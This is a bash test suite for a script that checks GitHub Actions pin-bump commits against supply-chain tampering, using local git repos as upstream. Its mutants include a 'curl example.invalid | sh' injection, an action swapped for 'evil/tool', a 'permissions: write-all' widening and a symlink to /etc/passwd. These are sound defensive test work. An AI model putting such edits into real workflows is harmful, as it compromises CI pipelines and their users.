#!/usr/bin/env bash
# SPDX-License-Identifier: MPL-2.0
# Hermetic tests for verify-pin-diff.sh: local git repos stand in for upstream.
# Every mutant is one way a bad "pin bump" could look; each must be refused.
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
T="$(mktemp -d)"; trap 'rm -rf -- "${T:?}"' EXIT
export GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@example.invalid GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@example.invalid
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
pass=0 failed=0

# Upstream: acme/tool has v1.0.0 and an annotated v1.1.0; evil/tool has v1.1.0.
mk_up() { git init -q -b main "$T/up/$1"; git -C "$T/up/$1" config uploadpack.allowAnySHA1InWant true; }
tag() { git -C "$T/up/$1" commit -q --allow-empty -m "$2"; if [ "${3:-}" = a ]; then git -C "$T/up/$1" tag -a -m "$2" "$2"; else git -C "$T/up/$1" tag "$2"; fi; git -C "$T/up/$1" rev-parse HEAD; }
mk_up acme/tool; OLD="$(tag acme/tool v1.0.0)"; NEW="$(tag acme/tool v1.1.0 a)"
mk_up acme/flows; FLOW="$(tag acme/flows v1.0.0)"
mk_up lib/dep
# shellcheck disable=SC2034  # DEP2 is used inside the single-quoted mutations
DEP1="$(tag lib/dep v1.0.0)"; DEP2="$(tag lib/dep v1.1.0)"
# shellcheck disable=SC2034  # used inside the single-quoted mutations
{
# Later releases of acme/tool: one with a covered nested action, one with an
# uncovered one, a tag on a tree, a pre-release, and a new reusable release.
rel() { printf 'name: t\nruns:\n  using: composite\n  steps:\n    - uses: %s\n' "$2" > "$T/up/acme/tool/action.yml"; git -C "$T/up/acme/tool" add action.yml; tag acme/tool "$1"; }
COVERED="$(rel v1.2.0 "lib/dep@$DEP1")"
UNCOVERED="$(rel v1.3.0 "other/thing@$DEP1")"
SUBPATH="$(rel v1.6.0 "LIB/dep@$DEP1")"
FLOAT="$(rel v1.7.0 "lib/dep@v1.0.0")"; FLOAT2="$(rel v1.8.0 "lib/dep@v1.0.0")"; MOVED="$(rel v1.9.0 "lib/dep@v1.1.0")"
SUB2="$(rel v1.10.0 "LIB/dep/actions/init@$DEP2")"; LOCAL="$(rel v1.11.0 "./.github/actions/helper")"
NEWPIN="$(rel v1.12.0 "lib/dep@$DEP2")"
SAME1="$(rel v1.13.0 "LIB/dep/actions/init@$DEP1")"; git -C "$T/up/acme/tool" commit -q --allow-empty -m again; SAME2="$(tag acme/tool v1.14.0)"
git -C "$T/up/acme/tool" tag v1.4.0 'HEAD^{tree}'; TREE="$(git -C "$T/up/acme/tool" rev-parse 'HEAD^{tree}')"
RC="$(tag acme/tool v1.5.0-rc.1)"
FLOW2="$(tag acme/flows v1.1.0)"
}
mk_up evil/tool; EVIL="$(tag evil/tool v1.1.0)"

W=.github/workflows/ci.yml L=.github/workflows/actions.lock
wf() { # wf <sha> <tag>
  printf 'name: ci\non: push\nenv:\n  uses: acme/tool@%s # v1.0.0\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: acme/tool@%s # %s\n      - uses: ./\n      - run: |\n          echo hello\n' "$OLD" "$1" "$2"
}
# A workflow whose only dependency is a job-level reusable call.
reuse() { printf 'name: r\non: push\njobs:\n  r:\n    uses: acme/flows/.github/workflows/x.yml@%s # v1.0.0\n' "$FLOW"; }
lock() { # lock <sha> <tag> [repo_id]
  printf "version: 'v0.0.3'\nworkflows:\n    '%s':\n        - 'acme/tool@%s'\n    '.github/workflows/reuse.yml':\n        - 'acme/flows@%s'\ndependencies:\n    'acme/tool@%s':\n        ref: '%s'\n        commit: 'sha1-%s'\n        owner_id: 1\n        repo_id: %s\n" "$W" "$1" "$FLOW" "$1" "$2" "$1" "${3:-2}"
  printf "        uses:\n            - 'lib/dep@%s'\n" "${DEP:-$DEP1}"
  printf "    'lib/dep@%s':\n        ref: '%s'\n        commit: 'sha1-%s'\n        owner_id: 5\n        repo_id: 6\n" "${DEP:-$DEP1}" "${DEPV:-v1.0.0}" "${DEP:-$DEP1}"
  printf "    'acme/flows@%s':\n        ref: 'v1.0.0'\n        commit: 'sha1-%s'\n        owner_id: 1\n        repo_id: 7\n" "$FLOW" "$FLOW"
}
R="$T/repo"; git init -q -b main "$R"; mkdir -p "$R/.github/workflows"
printf 'name: root\nruns:\n  using: composite\n  steps:\n    - run: true\n      shell: bash\n' > "$R/action.yml"
reuse > "$R/.github/workflows/reuse.yml"
wf "$OLD" v1.0.0 > "$R/$W"; lock "$OLD" v1.0.0 > "$R/$L"
echo readme > "$R/README"; git -C "$R" add -A; git -C "$R" commit -qm base; BASE="$(git -C "$R" rev-parse HEAD)"
: > "$T/holds"

# case <name> <expected rc> <expected text> <mutation shell code, run in $R>
t() {
  local name="$1" want="$2" text="$3" out rc
  git -C "$R" checkout -q -f "$BASE"; git -C "$R" clean -qfd
  wf "$NEW" v1.1.0 > "$R/$W"; lock "$NEW" v1.1.0 > "$R/$L"
  (cd "$R" && eval "$4")
  git -C "$R" add -A; git -C "$R" commit -qm "$name" --allow-empty
  out="$(VERIFY_UPSTREAM_BASE="$T/up" BUMP_HOLDS="$T/holds" bash "$HERE/verify-pin-diff.sh" "$R" "$BASE" HEAD 2>&1)"; rc=$?
  if [ "$rc" = "$want" ] && grep -qF -- "$text" <<<"$out"; then
    pass=$((pass + 1)); echo "  ok   $name"
  else
    failed=$((failed + 1)); echo "  FAIL $name: rc=$rc want=$want out=[$out]"
  fi
}
t "honest bump passes" 0 PASS ':'
t "sha is not the tag's commit" 1 "not $EVIL" 'wf "$EVIL" v1.1.0 > $W; lock "$EVIL" v1.1.0 > $L'
t "tag does not exist" 1 "does not exist" 'wf "$NEW" v9.9.9 > $W; lock "$NEW" v9.9.9 > $L'
t "downgrade" 1 "goes backwards" 'wf "$OLD" v0.9.0 > $W; lock "$OLD" v0.9.0 > $L'
t "action swapped" 1 "parsed YAML" 'sed -i s,acme/tool@,evil/tool@, $W'
t "run step edited too" 1 "parsed YAML" 'sed -i "s/echo hello/curl example.invalid | sh/" $W'
t "uses text inside a run block" 1 "parsed YAML" 'sed -i "s,echo hello,uses: acme/tool@$NEW # v1.1.0," $W'
t "line added" 1 "added or removed" 'echo "      - run: id" >> $W'
t "permission widened on a new line" 1 "added or removed" 'sed -i "s/^on: push/on: push\npermissions: write-all/" $W'
t "branch ref instead of SHA" 1 "parsed YAML" 'sed -i "s,@$NEW,@main," $W'
t "another file" 1 "not a workflow" 'echo x > README'
t "new workflow" 1 "only in-place edits" 'cp $W .github/workflows/extra.yml'
t "mode change" 1 "only in-place edits" 'chmod +x $W; git update-index --chmod=+x $W'
t "workflow made a symlink" 1 "only in-place edits" 'ln -sf /etc/passwd $W'
t "lock left stale" 1 "does not agree" 'lock "$OLD" v1.0.0 > $L'
t "lock commit swapped" 1 "disagrees with its own record" 'sed -i "s/sha1-$NEW/sha1-$EVIL/" $L'
t "lock record wholly forged" 1 "not $EVIL" 'lock "$EVIL" v1.1.0 > $L'
t "lock repo_id moved" 1 "different owner_id or repo_id" 'lock "$NEW" v1.1.0 999 > $L'
t "lock gains a dependency" 1 "new dependency" 'printf "    %s:\n        ref: %s\n        commit: %s\n        owner_id: 3\n        repo_id: 4\n" "'\''evil/tool@$EVIL'\''" v1.1.0 "sha1-$EVIL" >> $L'
t "env key named uses" 1 "parsed YAML" 'sed -i "s/^  uses: acme\/tool@$OLD # v1.0.0/  uses: acme\/tool@$NEW # v1.1.0/" $W'
t "lock drops a reusable call's coverage" 1 "coverage" 'wf "$OLD" v1.0.0 > $W; lock "$OLD" v1.0.0 > $L; FLOW="$FLOW" yq -i ".workflows[\".github/workflows/reuse.yml\"] = [] | del(.dependencies[\"acme/flows@\" + strenv(FLOW)])" $L'
echo 'ACME/Tool' > "$T/holds"; t "hold matches case-insensitively" 1 "is held" ':'; : > "$T/holds"
only_dep='wf "$OLD" v1.0.0 > $W; DEP=$DEP2 DEPV=v1.1.0 lock "$OLD" v1.0.0 > $L'
t "transitive-only bump needs a human" 1 "no workflow pin" "$only_dep"
# base at the newer version, head moves a transitive record back
NEWDEP="$BASE"; git -C "$R" checkout -q -f "$BASE"
DEP=$DEP2 DEPV=v1.1.0 lock "$OLD" v1.0.0 > "$R/$L"; git -C "$R" commit -qam newer-dep; BASE="$(git -C "$R" rev-parse HEAD)"
t "transitive dependency moved backwards" 1 "needs a human" 'wf "$OLD" v1.0.0 > $W; lock "$OLD" v1.0.0 > $L'
BASE="$NEWDEP"
echo lib/dep > "$T/holds"; t "held transitive dependency" 1 "needs a human" "$only_dep"; : > "$T/holds"
FIRST_PARTY_OWNERS=lib t "first-party transitive dependency" 1 "needs a human" "$only_dep"

# Spellings the bumper supports: quotes, and words after the version.
quoted() { wf "$1" "$2" | sed "s|- uses: acme/tool@$1 # $2\$|- uses: \"acme/tool@$1\" # $2 extra words|"; }
PLAIN="$BASE"; git -C "$R" checkout -q -f "$BASE"
quoted "$OLD" v1.0.0 > "$R/$W"; git -C "$R" commit -qam quoted; BASE="$(git -C "$R" rev-parse HEAD)"
t "quoted value with words after the version" 0 PASS 'quoted "$NEW" v1.1.0 > $W'
t "words after the version changed" 1 "trailing text changed" 'quoted "$NEW" v1.1.0 | sed "s/extra words/other words/" > $W'
t "quotes dropped" 1 "quoting changed" ':'
BASE="$PLAIN"

bump() { wf "$1" "$2" > $W; lock "$1" "$2" > $L; }
t "nested action already covered by the lock" 0 PASS 'bump "$COVERED" v1.2.0'
t "release adds an uncovered nested action" 1 "not covered" 'bump "$UNCOVERED" v1.3.0'
t "covered nested action spelled in another case" 0 PASS 'bump "$SUBPATH" v1.6.0'
t "a moved nested subpath call needs a human" 1 "nested subpath" 'bump "$SUB2" v1.10.0'
t "a release calling a local action needs a human" 1 "local action" 'bump "$LOCAL" v1.11.0'
keep="$BASE"; git -C "$R" checkout -q -f "$BASE"; wf "$SAME1" v1.13.0 > "$R/$W"; lock "$SAME1" v1.13.0 > "$R/$L"; git -C "$R" commit -qam same1; BASE="$(git -C "$R" rev-parse HEAD)"
t "an unchanged nested subpath call passes" 0 PASS 'bump "$SAME2" v1.14.0'
BASE="$keep"
# A second workflow uses another release under the same tag name.
with_old() { # reads a lock, adds old.yml and its record
  sed "s|^dependencies:|    '.github/workflows/old.yml':\n        - 'acme/tool@$COVERED'\ndependencies:\n    'acme/tool@$COVERED':\n        ref: 'v1.3.0'\n        commit: 'sha1-$COVERED'\n        owner_id: 1\n        repo_id: 2\n        uses:\n            - 'other/thing@$DEP1'\n    'other/thing@$DEP1':\n        ref: 'v1.0.0'\n        commit: 'sha1-$DEP1'\n        owner_id: 9\n        repo_id: 9|"
}
keep="$BASE"; git -C "$R" checkout -q -f "$BASE"
printf 'name: old\non: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: acme/tool@%s # v1.3.0\n' "$COVERED" > "$R/.github/workflows/old.yml"
lock "$OLD" v1.0.0 | with_old > "$R/$L"; git -C "$R" add -A; git -C "$R" commit -qm old; BASE="$(git -C "$R" rev-parse HEAD)"
t "another release of the same tag cannot cover a call" 1 "not covered" 'wf "$UNCOVERED" v1.3.0 > $W; lock "$UNCOVERED" v1.3.0 | with_old > $L'
BASE="$keep"
keep="$BASE"; git -C "$R" checkout -q -f "$BASE"; printf '.github export-ignore\n' > "$R/.gitattributes"; git -C "$R" add -A; git -C "$R" commit -qm attrs; BASE="$(git -C "$R" rev-parse HEAD)"
t "export-ignore does not hide files from the check" 0 PASS 'bump "$NEW" v1.1.0'
BASE="$keep"
keep="$BASE"; git -C "$R" checkout -q -f "$BASE"; lock "$OLD" v1.2.0 > "$R/$L"; git -C "$R" commit -qam newer-ref; BASE="$(git -C "$R" rev-parse HEAD)"
t "lock record version moved backwards" 1 "goes backwards" 'bump "$NEW" v1.1.0'
BASE="$keep"
t "tag points at a tree" 1 "not a commit" 'bump "$TREE" v1.4.0'
t "pre-release is refused" 1 "not a SHA-pinned" 'bump "$RC" v1.5.0-rc.1'
t "third-party reusable workflow bump needs a human" 1 "reusable workflow" 'wf "$OLD" v1.0.0 > $W; lock "$OLD" v1.0.0 | sed "s/$FLOW/$FLOW2/g; /acme\/flows@$FLOW2\x27:/{n;s/v1.0.0/v1.1.0/}" > $L; reuse | sed "s/$FLOW/$FLOW2/; s/v1.0.0/v1.1.0/" > .github/workflows/reuse.yml'
printf '%s' acme/tool > "$T/holds"; t "hold on a last line with no newline" 1 "is held" ':'; : > "$T/holds"

# a repository with no lock file at all
LOCKED="$BASE"; git -C "$R" checkout -q -f "$BASE"; git -C "$R" rm -q "$L"; git -C "$R" commit -qm no-lock; BASE="$(git -C "$R" rev-parse HEAD)"
t "no lock: a release calling nothing passes" 0 PASS 'wf "$NEW" v1.1.0 > $W; rm $L'
t "no lock: a release adding a nested action is refused" 1 "did not call" 'wf "$UNCOVERED" v1.3.0 > $W; rm $L'
# old release already calls lib/dep, the new one calls a later version of it
git -C "$R" checkout -q -f "$BASE"; wf "$COVERED" v1.2.0 > "$R/$W"; git -C "$R" commit -qam on-v12; NOLOCK="$BASE"; BASE="$(git -C "$R" rev-parse HEAD)"
t "no lock: same nested action at a newer pin passes" 0 PASS 'wf "$NEWPIN" v1.12.0 > $W; rm -f $L'
echo lib/dep > "$T/holds"; t "no lock: held nested action" 1 "is held" 'wf "$NEWPIN" v1.12.0 > $W; rm -f $L'; : > "$T/holds"
git -C "$R" checkout -q -f "$BASE"; wf "$FLOAT" v1.7.0 > "$R/$W"; git -C "$R" commit -qam on-v17; BASE="$(git -C "$R" rev-parse HEAD)"
t "no lock: an unchanged tag reference passes" 0 PASS 'wf "$FLOAT2" v1.8.0 > $W; rm -f $L'
t "no lock: a moved tag reference is refused" 1 "not pinned" 'wf "$MOVED" v1.9.0 > $W; rm -f $L'
BASE="$NOLOCK"
t "no lock: the first nested action is refused" 1 "did not call" 'wf "$UNCOVERED" v1.3.0 > $W; rm $L'
BASE="$LOCKED"

# Two subpaths of one repository (acme/multi), and a root action of its own.
mk_up acme/multi
sub_rel() { # sub_rel <tag> <bar's call> <root's call>
  local d="$T/up/acme/multi" f
  mkdir -p "$d/foo" "$d/bar"
  for f in "foo/action.yml lib/dep@$DEP1" "bar/action.yml $2" "action.yml $3"; do
    set -- "$1" "$2" "$3" "${f%% *}" "${f#* }"
    printf 'name: m\nruns:\n  using: composite\n  steps:\n    - uses: %s\n' "$5" > "$d/$4"
  done
  git -C "$d" add -A; tag acme/multi "$1"
}
# shellcheck disable=SC2034  # used inside the single-quoted mutations
{
M1="$(sub_rel v1.0.0 "lib/dep@$DEP1" "lib/dep@$DEP1")"
M2="$(sub_rel v1.1.0 "other/thing@$DEP1" "lib/dep@$DEP1")"
M3="$(sub_rel v1.2.0 "lib/dep@$DEP1" "other/thing@$DEP1")"
}
two() { printf 'name: two\non: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: acme/multi/foo@%s # %s\n      - uses: acme/multi/bar@%s # %s\n' "$1" "$2" "$1" "$2"; }
keep="$BASE"
git -C "$R" checkout -q -f "$BASE"; git -C "$R" rm -q "$L" "$R/.github/workflows/reuse.yml"; two "$M1" v1.0.0 > "$R/$W"; git -C "$R" commit -qam two; BASE="$(git -C "$R" rev-parse HEAD)"
t "no lock: a second subpath is read from the new release" 1 "did not call" 'two "$M2" v1.1.0 > $W; rm -f $L'
BASE="$keep"
mlock() { # mlock <sha> <tag>: one record for the repository
  printf "version: 'v0.0.3'\nworkflows:\n    '%s':\n        - 'acme/multi@%s'\ndependencies:\n    'acme/multi@%s':\n        ref: '%s'\n        commit: 'sha1-%s'\n        owner_id: 1\n        repo_id: 8\n        uses:\n            - 'lib/dep@%s'\n    'lib/dep@%s':\n        ref: 'v1.0.0'\n        commit: 'sha1-%s'\n        owner_id: 5\n        repo_id: 6\n" "$W" "$1" "$1" "$2" "$1" "$DEP1" "$DEP1" "$DEP1"
}
one() { printf 'name: one\non: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: acme/multi/foo@%s # %s\n' "$1" "$2"; }
git -C "$R" checkout -q -f "$BASE"; git -C "$R" rm -q "$R/.github/workflows/reuse.yml"; one "$M1" v1.0.0 > "$R/$W"; mlock "$M1" v1.0.0 > "$R/$L"; git -C "$R" commit -qam one; BASE="$(git -C "$R" rev-parse HEAD)"
t "lock: an unused root action does not count" 0 PASS 'one "$M3" v1.2.0 > $W; mlock "$M3" v1.2.0 > $L'
BASE="$keep"

echo acme/tool > "$T/holds"; t "held action" 1 "is held" ':'; : > "$T/holds"
FIRST_PARTY_OWNERS=acme t "first-party owner" 1 "first-party" ':'
mv "$T/up" "$T/up.gone"; t "upstream unreachable is an error, not a pass" 2 "cannot read tags" ':'; mv "$T/up.gone" "$T/up"

echo
[ "$failed" = 0 ] || { echo "verify-pin-diff-test: $failed failure(s), $pass passed"; exit 1; }
echo "verify-pin-diff-test: all $pass check(s) passed"
